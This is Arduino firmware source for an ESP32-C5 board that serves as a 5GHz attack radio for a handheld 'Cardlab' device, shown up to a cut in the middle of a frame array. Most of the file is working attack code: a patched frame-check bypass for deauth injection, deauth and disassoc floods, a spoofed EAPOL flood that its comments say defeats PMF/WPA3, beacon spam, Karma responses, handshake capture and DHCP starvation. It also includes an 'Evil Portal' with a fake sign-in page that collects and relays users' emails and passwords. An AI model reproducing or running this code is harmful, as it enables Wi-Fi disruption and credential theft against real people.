// ═══════════════════════════════════════════════════════════════════════════
//  c5_slave.ino  ─  ESP32-C5 5GHz radio slave for Cardlab
//
//  The Cardputer (ESP32-S3) has a 2.4GHz-only radio, so it can't touch 5GHz
//  WiFi at all. This sketch runs on an ESP32-C5 (dual-band, WiFi 6) wired
//  to the Cardputer over a UART. The C5 does the 5GHz radio work and reports
//  back over the serial link; the Cardputer stays the brain and drives the UI.
//
//  Protocol (one command per line, newline-terminated):
//    Cardputer → C5              C5 → Cardputer
//    ─────────────────────────   ─────────────────────────────────────────
//    PING                        PONG
//    SCAN5                       AP <bssid> <ch> <rssi> <ssid>  (0+ lines)
//                                END
//    DEAUTH5 <bssid> <ch>        OK DEAUTH <bssid>    (then continuously injects)
//                                DEAUTH <total_sent>            (~1/s heartbeat)
//    KICK5  <bssid> <mac> <ch>   OK KICK5 <mac>
//                                KICK <total_sent>              (~4/s heartbeat)
//    BADMSG5 <bssid> <mac> <ch>  OK BADMSG5 <mac>
//                                BADMSG <total_sent>            (~4/s heartbeat)
//    SNIFF5                      OK SNIFF5
//                                DEV <mac> <rssi> <ssid|blank>  (streaming, each new MAC)
//    KARMA5                      OK KARMA5
//                                HEARD <ssid>                   (streaming, each new SSID)
//    CAP5 <bssid> <ch>           OK CAP5
//                                EAPOL <len> <hexbytes>         (streaming)
//    BSPAM5 <count>              OK BSPAM READY
//    <ssid1>                       (send one SSID per line, count times)
//    …
//    <ssidn>                     OK BSPAM GO <count>
//                                BEACON <total_sent>            (streaming, ~1/s)
//    EAPOL5 <bssid> <ch>         OK EAPOL5
//    PORTAL5 <ssid>              OK PORTAL5 <ip> <C|B>
//                                PORTALSTAT <hits> <creds> <clients>  (~1/s)
//                                CRED <k=v> ...                       (on login; all fields)
//    PORTAL5HTML <b64len> <ssid> OK PORTAL5HTML READY
//    <b64 chunk1>                  (send base64(custom html) split into
//    …                                line-sized chunks, b64len chars total -
//    <b64 chunkN>                    no SD card here, so this is how the C5
//                                     ever sees a template dropped on the
//                                     Cardputer's SD card)
//                                OK PORTAL5 <ip> <C|B> (once decoded + AP is
//                                                       up - same reply as
//                                                       plain PORTAL5, then
//                                                       same PORTALSTAT/CRED
//                                                       stream as above)
//                                                       C|B says whether the
//                                                       custom page actually
//                                                       ended up in use, or
//                                                       it fell back to the
//                                                       built-in one
//    WEBUI5                      OK WEBUI5 <ssid> <ip>
//                                WEBUI5STAT <clients>                (~1/s)
//    JOIN5 <ssid> <pass>         OK JOIN5 <ip>              (blocks up to 15s)
//                                ERR JOIN5 TIMEOUT
//    DHCPSTARVE5                 OK DHCPSTARVE5   (must JOIN5 first)
//                                DHCP <total_sent>                   (~4/s)
//    HOSTSCAN5                   OK HOSTSCAN5     (must JOIN5 first)
//                                HOST <ip> <portmask>       (as hosts answer)
//                                HOSTDONE                   (sweep finished)
//    RSSI5 <bssid> <ch>          OK RSSI5
//                                RSSI <dbm>                 (~4/s while hearing beacons)
//    STOP                        OK STOP   (works from any streaming mode)
//    (unknown)                   ERR unknown
//
//  Wiring (matches config.h in the Cardlab firmware):
//    Cardputer G13 (TX) ──→ C5 GPIO5 (RX, C5_LINK_RX)
//    Cardputer G15 (RX) ←── C5 GPIO4 (TX, C5_LINK_TX)
//    GND ←────────────────→ GND  (share ground!)
//  Grove port alternative:
//    Cardputer G2  (TX) ──→ C5 GPIO5 (RX)
//    Cardputer G1  (RX) ←── C5 GPIO4 (TX)
//
//  Build: arduino-esp32 core 3.1.x+ with the ESP32-C5 board target selected.
//  The "-Wl,--allow-multiple-definition" flag is NOT needed here because the
//  ieee80211_raw_frame_sanity_check override is the ONLY definition we provide
//  (the linker picks ours over the library's, which is the intended behaviour).
// ═══════════════════════════════════════════════════════════════════════════
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <WiFiUdp.h>
#include <DNSServer.h>
#include <WebServer.h>
#include "mbedtls/base64.h"   // decodes the custom portal template sent by PORTAL5HTML
#include "lwip/etharp.h"      // etharp_find_addr() for HOSTSCAN5 MAC lookup

// ── ieee80211_raw_frame_sanity_check override ──────────────────────────────
// Recent ESP-IDF / Arduino-ESP32 cores gate esp_wifi_80211_tx() behind this
// internal function, which rejects injected deauth/disassoc management frames.
// Returning 0 (= "passes the check") is the same fix Bruce, Evil-M5Project
// and GhostESP use to make deauth actually transmit on the ESP32 family.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t, int32_t, int32_t) {
    return 0;
}

// ── Link UART pins ─────────────────────────────────────────────────────────
#define C5_LINK_UART   1         // UART1 (UART0 = USB console)
#define C5_LINK_RX     5         // ← Cardputer TX (G13 or Grove G2)
#define C5_LINK_TX     4         // → Cardputer RX (G15 or Grove G1)
#define C5_LINK_BAUD   115200    // MUST match C5_BAUD in the Cardputer's config.h
HardwareSerial Link(C5_LINK_UART);

// ── 5GHz channel table (US / most-world unlicensed channels) ──────────────
static const uint8_t CHAN5[] = {
    36, 40, 44, 48,
    52, 56, 60, 64,
    100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 144,
    149, 153, 157, 161, 165
};
static const int NCHAN5 = (int)(sizeof(CHAN5) / sizeof(CHAN5[0]));
static int g_chan5Idx = 0;   // shared hop index for sniff / karma

// AP mode (Evil Portal / Web UI) is only legal on non-DFS 5GHz channels -
// esp-idf enforces this itself (SoftAP can't start on a DFS channel unless a
// STA is already associated there via CSA), so we just pick from this list
// rather than the full CHAN5 table and never hit that restriction at all.
static const uint8_t CHAN5_NONDFS[] = {36, 40, 44, 48, 149, 153, 157, 161, 165};
static const int NCHAN5_NONDFS = (int)(sizeof(CHAN5_NONDFS) / sizeof(CHAN5_NONDFS[0]));

// ── State machine ──────────────────────────────────────────────────────────
// LOADING_NAMES is a sub-state of BSPAMMING: we're collecting SSID lines from
// the Cardputer before we start beaconing. Every other streaming state goes
// directly to its active loop. The switch in loop() drives work for each state.
// PORTALING/WEBUIING run a live softAP+server session; DHCPSTARVING/
// HOSTSCANNING run against a network already joined via the (blocking, not a
// mode of its own) JOIN5 command.
enum C5Mode { IDLE, LOADING_NAMES, LOADING_HTML, SNIFFING, KARMAING, CAPTURING, BSPAMMING,
              PORTALING, WEBUIING, DHCPSTARVING, HOSTSCANNING, RSSIING, KICKING, BADMSGING };
static C5Mode  g_mode  = IDLE;
static Stream* g_reply = nullptr;   // stream that owns the current mode

// Whether JOIN5 last succeeded and we're still associated - DHCPSTARVE5 and
// HOSTSCAN5 both require this, since they operate on the joined network
// rather than doing their own radio work.
static bool g_joinedNet = false;

// ── Random locally-administered unicast MAC ────────────────────────────────
static void randMac5(uint8_t out[6]) {
    for (int i = 0; i < 6; i++) out[i] = (uint8_t)esp_random();
    out[0] = (out[0] & 0xFE) | 0x02;   // locally administered, unicast
}

static void radioBegin() {
    WiFi.persistent(false);
    WiFi.mode(WIFI_MODE_STA);
    WiFi.disconnect(false, true);
    esp_wifi_set_ps(WIFI_PS_NONE);
    // REVERTED (Aug 2026): AUTO band mode broke SCAN5's 5GHz visibility -
    // esp-idf has a known issue where AUTO intermittently times out 5GHz
    // scans (that's the whole reason the original code forced 5G_ONLY).
    // Keep the default at 5G_ONLY; per-command handlers that need 2.4GHz
    // call setBandForCh() which explicitly switches. JOIN5 handles its
    // own band mode based on the channel arg the Cardputer now sends.
    esp_err_t bandErr = esp_wifi_set_band_mode(WIFI_BAND_MODE_5G_ONLY);
    Serial.printf("band mode 5G_ONLY: %s\n", bandErr == ESP_OK ? "OK" : esp_err_to_name(bandErr));
}

// Switch the radio band based on the channel a command wants to operate on.
// Called before esp_wifi_set_channel() for channel-locked commands.
// ch 1..14 = 2.4GHz, ch >= 36 = 5GHz. AUTO covers both but a locked mode is
// faster to switch on, so pick specifically. Returns true if switch OK.
static bool setBandForCh(int ch) {
    wifi_band_mode_t want = (ch <= 14) ? WIFI_BAND_MODE_2G_ONLY : WIFI_BAND_MODE_5G_ONLY;
    return esp_wifi_set_band_mode(want) == ESP_OK;
}

// Parse "AA:BB:CC:DD:EE:FF" (or without colons) into 6 bytes.
static bool parseMac(const char* s, uint8_t out[6]) {
    int b = 0, hi = -1;
    for (const char* p = s; *p && b < 6; p++) {
        int v = -1; char c = *p;
        if      (c >= '0' && c <= '9') v = c - '0';
        else if (c >= 'a' && c <= 'f') v = c - 'a' + 10;
        else if (c >= 'A' && c <= 'F') v = c - 'A' + 10;
        else continue;
        if (hi < 0) hi = v; else { out[b++] = (uint8_t)((hi << 4) | v); hi = -1; }
    }
    return b == 6;
}

// ── Frame builders ─────────────────────────────────────────────────────────
static uint16_t buildDeauth5(uint8_t* out, const uint8_t bssid[6],
                              const uint8_t dst[6], uint8_t reason) {
    uint16_t n = 0;
    out[n++]=0xC0; out[n++]=0x00; out[n++]=0x00; out[n++]=0x00;
    memcpy(out+n, dst,   6); n+=6;
    memcpy(out+n, bssid, 6); n+=6;
    memcpy(out+n, bssid, 6); n+=6;
    out[n++]=0x00; out[n++]=0x00;
    out[n++]=reason; out[n++]=0x00;
    return n;
}

static uint16_t buildBeacon5(uint8_t* out, const uint8_t bssid[6],
                              const char* ssid, uint8_t ch) {
    uint16_t n = 0;
    out[n++]=0x80; out[n++]=0x00; out[n++]=0x00; out[n++]=0x00;
    for (int i=0;i<6;i++) out[n++]=0xFF;             // addr1 = broadcast
    memcpy(out+n, bssid, 6); n+=6;
    memcpy(out+n, bssid, 6); n+=6;
    out[n++]=0x00; out[n++]=0x00;
    for (int i=0;i<8;i++) out[n++]=0x00;             // timestamp
    out[n++]=0x64; out[n++]=0x00;                    // interval 100 TU
    out[n++]=0x01; out[n++]=0x04;                    // caps: ESS
    uint8_t sl = (uint8_t)strlen(ssid); if (sl>32) sl=32;
    out[n++]=0x00; out[n++]=sl;
    memcpy(out+n, ssid, sl); n+=sl;
    out[n++]=0x01; out[n++]=0x08;
    out[n++]=0x82; out[n++]=0x84; out[n++]=0x8B; out[n++]=0x96;
    out[n++]=0x24; out[n++]=0x30; out[n++]=0x48; out[n++]=0x6C;
    out[n++]=0x03; out[n++]=0x01; out[n++]=ch;
    return n;
}

static uint16_t buildProbeResp5(uint8_t* out, const uint8_t bssid[6],
                                 const uint8_t dst[6], const char* ssid, uint8_t ch) {
    uint16_t n = 0;
    out[n++]=0x50; out[n++]=0x00; out[n++]=0x00; out[n++]=0x00;
    memcpy(out+n, dst,   6); n+=6;
    memcpy(out+n, bssid, 6); n+=6;
    memcpy(out+n, bssid, 6); n+=6;
    out[n++]=0x00; out[n++]=0x00;
    for (int i=0;i<8;i++) out[n++]=0x00;
    out[n++]=0x64; out[n++]=0x00;
    out[n++]=0x01; out[n++]=0x04;
    uint8_t sl = (uint8_t)strlen(ssid); if (sl>32) sl=32;
    out[n++]=0x00; out[n++]=sl;
    memcpy(out+n, ssid, sl); n+=sl;
    out[n++]=0x01; out[n++]=0x08;
    out[n++]=0x82; out[n++]=0x84; out[n++]=0x8B; out[n++]=0x96;
    out[n++]=0x24; out[n++]=0x30; out[n++]=0x48; out[n++]=0x6C;
    out[n++]=0x03; out[n++]=0x01; out[n++]=ch;
    return n;
}

// ══════════════════════════════════════════════════════════════════════════
//  SNIFF5 - promiscuous probe-request capture
// ══════════════════════════════════════════════════════════════════════════
// Only captures probe requests (not data frames). Each unique source MAC is
// sent to the Cardputer once as "DEV <mac> <rssi> <ssid>". Channel hops
// across all 5GHz channels every 300ms to catch roaming devices.
struct Sight5 { uint8_t mac[6]; char ssid[33]; int8_t rssi; };
constexpr int SNIFF_RING = 32;
static Sight5       g_sniffRing[SNIFF_RING];
static volatile int g_sniffHead = 0, g_sniffTail = 0;
static uint8_t      g_sniffSeenMac[64][6]; static int g_sniffSeenN = 0;
static uint32_t     g_sniff5LastHop = 0;

static void IRAM_ATTR sniff5Cb(void* buf, wifi_promiscuous_pkt_type_t /*type*/) {
    auto* p = (wifi_promiscuous_pkt_t*)buf;
    const uint8_t* f = p->payload;
    uint16_t len = p->rx_ctrl.sig_len;
    if (len < 24) return;
    // Probe requests only (management, subtype 0x4)
    if ((f[0] & 0x0C) != 0x00 || (f[0] & 0xF0) != 0x40) return;
    const uint8_t* src = f + 10;   // addr2 = transmitter
    char ssid[33] = ""; uint8_t sl = 0;
    if (len >= 26 && f[24] == 0x00) {
        sl = f[25]; if (sl > 32 || 26u + sl > len) sl = 0;
        if (sl) { memcpy(ssid, f+26, sl); ssid[sl] = 0; }
    }
    int next = (g_sniffHead + 1) % SNIFF_RING;
    if (next == g_sniffTail) return;   // ring full, drop
    Sight5& s = g_sniffRing[g_sniffHead];
    memcpy(s.mac, src, 6);
    memcpy(s.ssid, ssid, sl+1);
    s.rssi = (int8_t)p->rx_ctrl.rssi;
    g_sniffHead = next;
}

// ══════════════════════════════════════════════════════════════════════════
//  KARMA5 - probe-request intercept + auto-respond
// ══════════════════════════════════════════════════════════════════════════
struct KarmaProbe { char ssid[33]; uint8_t mac[6]; uint8_t ch; };
constexpr int KARMA_RING = 16;
static KarmaProbe   g_karmaRing[KARMA_RING];
static volatile int g_karmaHead = 0, g_karmaTail = 0;
static char         g_karmaHeard[16][33]; static int g_karmaHeardN = 0;
static uint8_t      g_karmaBssid[6];
static volatile uint8_t g_karmaCurCh = 36;
static uint32_t     g_karma5LastHop = 0;

static void IRAM_ATTR karma5Cb(void* buf, wifi_promiscuous_pkt_type_t /*type*/) {
    auto* p = (wifi_promiscuous_pkt_t*)buf;
    const uint8_t* f = p->payload;
    uint16_t len = p->rx_ctrl.sig_len;
    if (len < 26) return;
    if ((f[0] & 0x0C) != 0x00 || (f[0] & 0xF0) != 0x40) return;
    if (f[24] != 0x00) return;
    uint8_t sl = f[25]; if (sl == 0 || sl > 32 || 26u + sl > len) return;
    int next = (g_karmaHead + 1) % KARMA_RING;
    if (next == g_karmaTail) return;
    KarmaProbe& r = g_karmaRing[g_karmaHead];
    memcpy(r.ssid, f+26, sl); r.ssid[sl] = 0;
    memcpy(r.mac, f+10, 6);
    r.ch = g_karmaCurCh;
    g_karmaHead = next;
}

// ══════════════════════════════════════════════════════════════════════════
//  CAP5 - EAPOL frame capture for handshake + PMKID
// ══════════════════════════════════════════════════════════════════════════
struct Cap5Frame { uint16_t len; uint8_t data[256]; };
constexpr int CAP5_RING = 8;
static Cap5Frame    g_cap5Ring[CAP5_RING];
static volatile int g_cap5Head = 0, g_cap5Tail = 0;
static uint8_t      g_cap5Target[6]; static uint8_t g_cap5Ch = 36;
static uint32_t     g_cap5LastDeauth = 0;

static bool isEapol5(const uint8_t* f, uint16_t len) {
    if ((f[0] & 0x0C) != 0x08) return false;            // must be data
    uint8_t hdr = 24 + (((f[0] & 0xF0) == 0x80) ? 2 : 0);  // +2 for QoS
    if ((f[1] & 0x03) == 0x03 || len < hdr + 8) return false;
    const uint8_t* llc = f + hdr;
    return llc[0]==0xAA && llc[1]==0xAA && llc[2]==0x03 &&
           llc[6]==0x88 && llc[7]==0x8E;
}

static void IRAM_ATTR cap5Cb(void* buf, wifi_promiscuous_pkt_type_t /*type*/) {
    auto* p = (wifi_promiscuous_pkt_t*)buf;
    const uint8_t* f = p->payload;
    uint16_t len = p->rx_ctrl.sig_len;
    if (len < 24 || !isEapol5(f, len)) return;
    int next = (g_cap5Head + 1) % CAP5_RING;
    if (next == g_cap5Tail) return;
    uint16_t n = len > 256 ? 256 : len;
    g_cap5Ring[g_cap5Head].len = n;
    memcpy(g_cap5Ring[g_cap5Head].data, f, n);
    g_cap5Head = next;
}

// ══════════════════════════════════════════════════════════════════════════
//  BSPAM5 - beacon spam on 5GHz channels
// ══════════════════════════════════════════════════════════════════════════
constexpr int MAX_BSPAM5 = 128;
static char     g_bspamNames[MAX_BSPAM5][33];
static uint8_t  g_bspamMacs[MAX_BSPAM5][6];
static int      g_bspamN = 0, g_bspamExpected = 0, g_bspamPos = 0;
static uint32_t g_bspamSent = 0;
static uint32_t g_bspamLastHop = 0, g_bspamLastReport = 0;
static int      g_bspamChanIdx = 0;

// ══════════════════════════════════════════════════════════════════════════
//  PORTAL5 - Evil Portal on 5GHz (softAP + captive DNS + fake sign-in)
// ══════════════════════════════════════════════════════════════════════════
// Unlike every command above, this one has to run its own live network
// session (an AP handing out IPs, DNS, and an HTTP server) rather than a
// single radio operation - so it lives entirely on the C5, with the
// Cardputer only relaying status/credential lines over UART and writing
// them to its SD card (the C5 doesn't have one).
//
// Captive bring-up mirrors Cardputer GhostESP-style portals: softAP at
// 192.168.4.1, DNS TTL 30, Android/Apple/Windows/Linux probe URIs that 302
// to /login, catch-all that logs any posted fields, and multi-query DNS
// drain in the PORTALING loop.
static DNSServer*  g_portalDns = nullptr;
static WebServer*  g_portalWeb = nullptr;
static uint32_t    g_portalHits = 0, g_portalCreds = 0;
static uint32_t    g_portalLastReport = 0;

// Custom sign-in page pushed over from the Cardputer's SD card via
// PORTAL5HTML (base64-encoded - the line protocol can't carry a raw HTML
// file's own newlines). nullptr = no custom page loaded, serve PORTAL5_HTML
// below instead. Matches PORTAL_C5_MAX in tool_wifi_net.cpp (128KB). Bounded
// by HP SRAM (~384KB) while Wi-Fi is up - not the module's 4MB flash. Both
// the incoming base64 buffer and the decoded buffer are sized to the actual
// transfer (see LOADING_HTML in handleLine()), not this ceiling; this just
// rejects oversized announces before malloc.
constexpr size_t PORTAL5_HTML_MAX     = 128 * 1024;                    // plain bytes
constexpr size_t PORTAL5_HTML_B64_MAX = 4 * ((PORTAL5_HTML_MAX + 2) / 3) + 8;
static char*  g_portalCustomHtml = nullptr;   // decoded page, malloc'd when active
static char*  g_portalHtmlB64    = nullptr;   // accumulates incoming base64 text during LOADING_HTML
static size_t g_portalHtmlB64Expect = 0, g_portalHtmlB64Got = 0;
static char   g_portalHtmlSsid[33];

static const char* PORTAL5_HTML =
  "<!doctype html><html><head><meta name=viewport content='width=device-width,initial-scale=1'>"
  "<title>Sign in</title><style>body{font-family:sans-serif;background:#f4f4f4;margin:0}"
  ".c{max-width:340px;margin:40px auto;background:#fff;padding:24px;border-radius:10px;"
  "box-shadow:0 2px 8px #0002}h2{margin:0 0 4px}p{color:#666;font-size:14px}"
  "input{width:100%;padding:12px;margin:8px 0;border:1px solid #ccc;border-radius:6px;box-sizing:border-box}"
  "button{width:100%;padding:12px;background:#1a73e8;color:#fff;border:0;border-radius:6px;font-size:16px}"
  "</style></head><body><div class=c><h2>WiFi Sign-in</h2>"
  "<p>Please sign in to access the internet.</p>"
  "<form method=POST action=/login><input name=u placeholder=Email>"
  "<input name=p type=password placeholder=Password>"
  "<button>Connect</button></form></div></body></html>";

static void portal5Root() {
    g_portalHits++;
    g_portalWeb->send(200, "text/html", g_portalCustomHtml ? g_portalCustomHtml : PORTAL5_HTML);
}
static void portal5Login() {
    g_portalCreds++;
    // Log every form/query field (built-in uses u/p; SD templates vary).
    // g_reply is safe here: handleClient() only runs from loop().
    if (g_reply) {
        g_reply->print("CRED");
        for (int i = 0; i < g_portalWeb->args(); i++) {
            g_reply->printf(" %s=%s", g_portalWeb->argName(i).c_str(),
                            g_portalWeb->arg(i).c_str());
        }
        if (g_portalWeb->args() == 0) g_reply->print(" (empty)");
        g_reply->print('\n');
    }
    g_portalWeb->send(200, "text/html", "<html><body style='font-family:sans-serif;text-align:center;margin-top:60px'>"
                                        "<h3>Connecting...</h3><p>Please wait.</p></body></html>");
}

// GhostESP-style captive probes: 302 into the login page so Android/iOS/
// Windows/Linux connectivity checks open the portal instead of silently
// succeeding. Same URI table as Cardputer tool_wifi_net.cpp.
static void portal5CaptiveRedirect() {
    g_portalWeb->sendHeader("Location", "http://192.168.4.1/login", true);
    g_portalWeb->sendHeader("Cache-Control", "no-store", true);
    g_portalWeb->send(302, "text/plain", "");
}
static void portal5LoginPage() { portal5Root(); }
static void portal5CatchAll() {
    if (g_portalWeb->args() > 0) { portal5Login(); return; }
    portal5Root();
}
static void portal5RegisterRoutes(WebServer* web) {
    web->on("/", HTTP_GET, portal5LoginPage);
    web->on("/login", HTTP_GET, portal5LoginPage);
    web->on("/login", HTTP_POST, portal5Login);
    web->on("/generate_204", HTTP_GET, portal5CaptiveRedirect);
    web->on("/gen_204", HTTP_GET, portal5CaptiveRedirect);
    web->on("/hotspot-detect.html", HTTP_GET, portal5CaptiveRedirect);
    web->on("/library/test/success.html", HTTP_GET, portal5CaptiveRedirect);
    web->on("/ncsi.txt", HTTP_GET, portal5CaptiveRedirect);
    web->on("/connecttest.txt", HTTP_GET, portal5CaptiveRedirect);
    web->on("/redirect", HTTP_GET, portal5CaptiveRedirect);
    web->on("/success.txt", HTTP_GET, portal5CaptiveRedirect);
    web->on("/canonical.html", HTTP_GET, portal5CaptiveRedirect);
    web->on("/post", portal5CatchAll);
    web->onNotFound(portal5CatchAll);
}

// Shared by the plain PORTAL5 handler and the LOADING_HTML completion path
// below - both end up needing the exact same softAP + DNS + web server
// bring-up, just with g_portalCustomHtml either left null (built-in page) or
// already decoded and in place (custom page) before this runs.
static void startPortal5(const char* ssid, Stream& reply) {
    // Captive probe table + open softAP. Avoid softAPConfig/set_bandwidth/
    // nullptr password - those have panicked WiFi bring-up on sibling boards;
    // default AP IP is already 192.168.4.1.
    // Free any prior DNS/HTTP session first (repeat PORTAL5 without STOP).
    if (g_portalWeb) { g_portalWeb->stop(); delete g_portalWeb; g_portalWeb = nullptr; }
    if (g_portalDns) { g_portalDns->stop(); delete g_portalDns; g_portalDns = nullptr; }

    WiFi.softAPdisconnect(true);
    WiFi.disconnect(true, true);
    WiFi.mode(WIFI_OFF);
    delay(80);
    WiFi.mode(WIFI_AP);
    bool apOk = WiFi.softAP(ssid, "", CHAN5_NONDFS[0], 0, 4);
    if (!apOk) {
        WiFi.softAPdisconnect(true);
        WiFi.mode(WIFI_OFF);
        delay(100);
        WiFi.mode(WIFI_AP);
        WiFi.softAP(ssid, "", CHAN5_NONDFS[0], 0, 4);
    }
    esp_wifi_set_ps(WIFI_PS_NONE);
    esp_wifi_set_band_mode(WIFI_BAND_MODE_5G_ONLY);

    IPAddress apIP = WiFi.softAPIP();
    g_portalDns = new DNSServer();
    g_portalDns->setTTL(30);
    bool dnsOk = false;
    for (int attempt = 0; attempt < 3 && !dnsOk; attempt++) {
        dnsOk = g_portalDns->start(53, "*", apIP);
        if (!dnsOk) delay(150);
    }

    g_portalWeb = new WebServer(80);
    portal5RegisterRoutes(g_portalWeb);
    g_portalWeb->begin();
    g_portalHits = g_portalCreds = 0; g_portalLastReport = millis();
    // CRITICAL: emit the OK reply BEFORE flipping g_mode to PORTALING - if
    // the mode flip happens first, the loop() PORTALING branch can queue a
    // PORTALSTAT heartbeat that interleaves with (or beats) the OK line on
    // the wire. The Cardputer used to see the PORTALSTAT and give up
    // waiting for the OK, showing "no C5 slave" while 5GHz was actually
    // radiating fine.
    reply.printf("OK PORTAL5 %s %c\n", apIP.toString().c_str(),
                 g_portalCustomHtml ? 'C' : 'B');
    g_mode = PORTALING; g_reply = &reply;
    (void)dnsOk;
}

// ══════════════════════════════════════════════════════════════════════════
//  RSSI5 - live RSSI for one 5GHz BSSID (promiscuous beacons on its channel)
// ══════════════════════════════════════════════════════════════════════════
static uint8_t  g_rssi5Bssid[6];
static uint8_t  g_rssi5Ch = 36;
static volatile int8_t g_rssi5Val = -127;
static volatile bool   g_rssi5Have = false;
static uint32_t g_rssi5LastReport = 0;

static void IRAM_ATTR rssi5Cb(void* buf, wifi_promiscuous_pkt_type_t /*type*/) {
    auto* p = (wifi_promiscuous_pkt_t*)buf;
    const uint8_t* f = p->payload;
    uint16_t len = p->rx_ctrl.sig_len;
    if (len < 24) return;
    // Beacon or probe response; BSSID at addr3 (offset 16).
    uint8_t fc0 = f[0] & 0xFC;
    if (fc0 != 0x80 && fc0 != 0x50) return;
    if (memcmp(f + 16, g_rssi5Bssid, 6) != 0) return;
    g_rssi5Val = (int8_t)p->rx_ctrl.rssi;
    g_rssi5Have = true;
}

// ══════════════════════════════════════════════════════════════════════════
//  WEBUI5 - friendly softAP + status page on 5GHz
// ══════════════════════════════════════════════════════════════════════════
static WebServer* g_uiWeb = nullptr;
static uint32_t   g_webuiLastReport = 0;
static char       g_webui5Ssid[24];

static void webui5Root() {
    String h = "<!doctype html><html><head><meta name=viewport content='width=device-width,initial-scale=1'>"
               "<title>Cardlab 5GHz</title><style>body{font-family:sans-serif;background:#101418;color:#eee;margin:0;padding:16px}"
               "h2{color:#f8a010}a,button{display:inline-block;background:#1a73e8;color:#fff;padding:10px 16px;"
               "border:0;border-radius:6px;text-decoration:none;margin:4px 0}table{width:100%;border-collapse:collapse}"
               "td{border-bottom:1px solid #333;padding:6px 4px;font-size:14px}</style></head><body>";
    h += "<h2>Cardlab 5GHz (C5)</h2>";
    h += "<p>Uptime: " + String(millis() / 1000) + "s &nbsp; Free heap: " + String(ESP.getFreeHeap()) + "</p>";
    h += "<a href=/scan>Scan 5GHz networks</a>";
    // The C5 module has no SD card of its own (only the main Cardputer
    // board does), so there's no file manager here to link to -- said
    // outright rather than leaving it looking like a missing feature. Join
    // the 2.4GHz AP instead for /fm.
    h += "<p style='color:#999;font-size:13px'>No SD card on this radio &mdash; "
         "join the 2.4GHz network shown on the Cardputer's screen to browse files.</p>";
    h += "</body></html>";
    g_uiWeb->send(200, "text/html", h);
}
static void webui5Scan() {
    int n = WiFi.scanNetworks(false, true);
    String h = "<!doctype html><html><head><meta name=viewport content='width=device-width,initial-scale=1'>"
               "<title>5GHz scan</title><style>body{font-family:sans-serif;background:#101418;color:#eee;margin:0;padding:16px}"
               "td{border-bottom:1px solid #333;padding:6px 4px;font-size:14px}a{color:#f8a010}</style></head><body>";
    h += "<a href=/>&larr; back</a><h3>" + String(n) + " 5GHz networks</h3><table>";
    for (int i = 0; i < n; i++) {
        if (WiFi.channel(i) <= 14) continue;   // shouldn't happen (band mode is 5G-only) but be safe
        String s = WiFi.SSID(i); if (s.length() == 0) s = "&lt;hidden&gt;";
        h += "<tr><td>" + s + "</td><td>ch" + String(WiFi.channel(i)) + "</td><td>" + String(WiFi.RSSI(i)) + "dBm</td></tr>";
    }
    h += "</table></body></html>";
    WiFi.scanDelete();
    g_uiWeb->send(200, "text/html", h);
}

// ══════════════════════════════════════════════════════════════════════════
//  JOIN5 / DHCPSTARVE5 / HOSTSCAN5 - joined-network tools on 5GHz
// ══════════════════════════════════════════════════════════════════════════
static WiFiUDP  g_dhcpUdp;
static uint32_t g_dhcpSent = 0, g_dhcpLastReport = 0;

static const uint16_t HOSTSCAN5_PORTS[] = {80, 443, 22, 23, 8080};
static const int HOSTSCAN5_NPORTS = 5;
static int g_hostScanHost = 1;      // next host octet to probe, 1..254

// ══════════════════════════════════════════════════════════════════════════
//  IDLE deauth state (set by DEAUTH5 command, clears on STOP)
// ══════════════════════════════════════════════════════════════════════════
static uint8_t g_target[6];
static int     g_targetCh = 0;
static bool    g_deauthing = false;
static uint32_t g_deauthSent = 0;
static uint32_t g_deauthLastReport = 0;

// KICKING - unicast deauth+disassoc flood at a single joined-network client.
// Same wire as DEAUTH5 but addr1 = one target MAC, not broadcast.
static uint8_t  g_kickBssid[6], g_kickTarget[6];
static int      g_kickCh = 0;
static uint32_t g_kickSent = 0, g_kickLastReport = 0;

// BADMSGING - spoofed EAPOL Message 1 flood (bypasses PMF/WPA3) at one client.
// Rides inside a data frame, not a management frame, so 802.11w protection
// does NOT apply.
static uint8_t  g_badmsgBssid[6], g_badmsgTarget[6];
static int      g_badmsgCh = 0;
static uint32_t g_badmsgSent = 0, g_badmsgLastReport = 0;

// Build a unicast deauth (or disassoc if subtype flipped) from BSSID -> client.
static uint16_t buildUnicastDeauth5(uint8_t* out, const uint8_t bssid[6],
                                     const uint8_t dst[6], uint8_t reason) {
    return buildDeauth5(out, bssid, dst, reason);   // same shape; addr1=dst
}

// Build a spoofed EAPOL Message 1 with the Install bit set - most supplicants
// react to this by dropping the connection themselves. Not a management
// frame, so PMF (802.11w) doesn't protect against it.
static uint16_t buildBadMsg5(uint8_t* out, const uint8_t bssid[6],
                              const uint8_t dst[6]) {
    uint16_t n = 0;
    // 802.11 data header, from-DS (AP -> STA)
    out[n++]=0x08; out[n++]=0x02;             // type=data, from-DS
    out[n++]=0x00; out[n++]=0x00;             // duration
    memcpy(out+n, dst,   6); n+=6;            // addr1 = STA (target)
    memcpy(out+n, bssid, 6); n+=6;            // addr2 = BSSID
    memcpy(out+n, bssid, 6); n+=6;            // addr3 = BSSID
    out[n++]=0x00; out[n++]=0x00;             // seq
    // LLC/SNAP -> EAPOL
    out[n++]=0xAA; out[n++]=0xAA; out[n++]=0x03;
    out[n++]=0x00; out[n++]=0x00; out[n++]=0x00;
    out[n++]=0x88; out[n++]=0x8E;             // ethertype EAPOL
    // EAPOL header
    out[n++]=0x02;                            // version=2
    out[n++]=0x03;                            // type=Key
    out[n++]=0x00; out[n++]=0x5F;             // length=95
    // EAPOL-Key body (WPA2, key desc type 2)
    out[n++]=0x02;                            // desc type = RSN
    out[n++]=0x00; out[n++]=0x8A;             // key info: pairwise + Install + Ack + HMAC-SHA1
    out[n++]=0x00; out[n++]=0x10;             // key length
    for (int i = 0; i < 8; i++) out[n++]=0x00; // replay counter
    for (int i = 0; i < 32; i++) out[n++]=(uint8_t)esp_random(); // random ANonce
    for (int i = 0; i < 16; i++) out[n++]=0x00; // IV
    for (int i = 0; i < 8; i++)  out[n++]=0x00; // RSC
    for (int i = 0; i < 8; i++)  out[n++]=0x00; // reserved
    for (int i = 0; i < 16; i++) out[n++]=0x00; // MIC (invalid - "Bad Msg")
    out[n++]=0x00; out[n++]=0x00;              // key data length = 0
    return n;
}

// Legacy single-direction deauth burst (16 frames, AP→broadcast)
static void sendDeauth(const uint8_t bssid[6]) {
    uint8_t f[26] = {
        0xC0, 0x00, 0x00, 0x00,
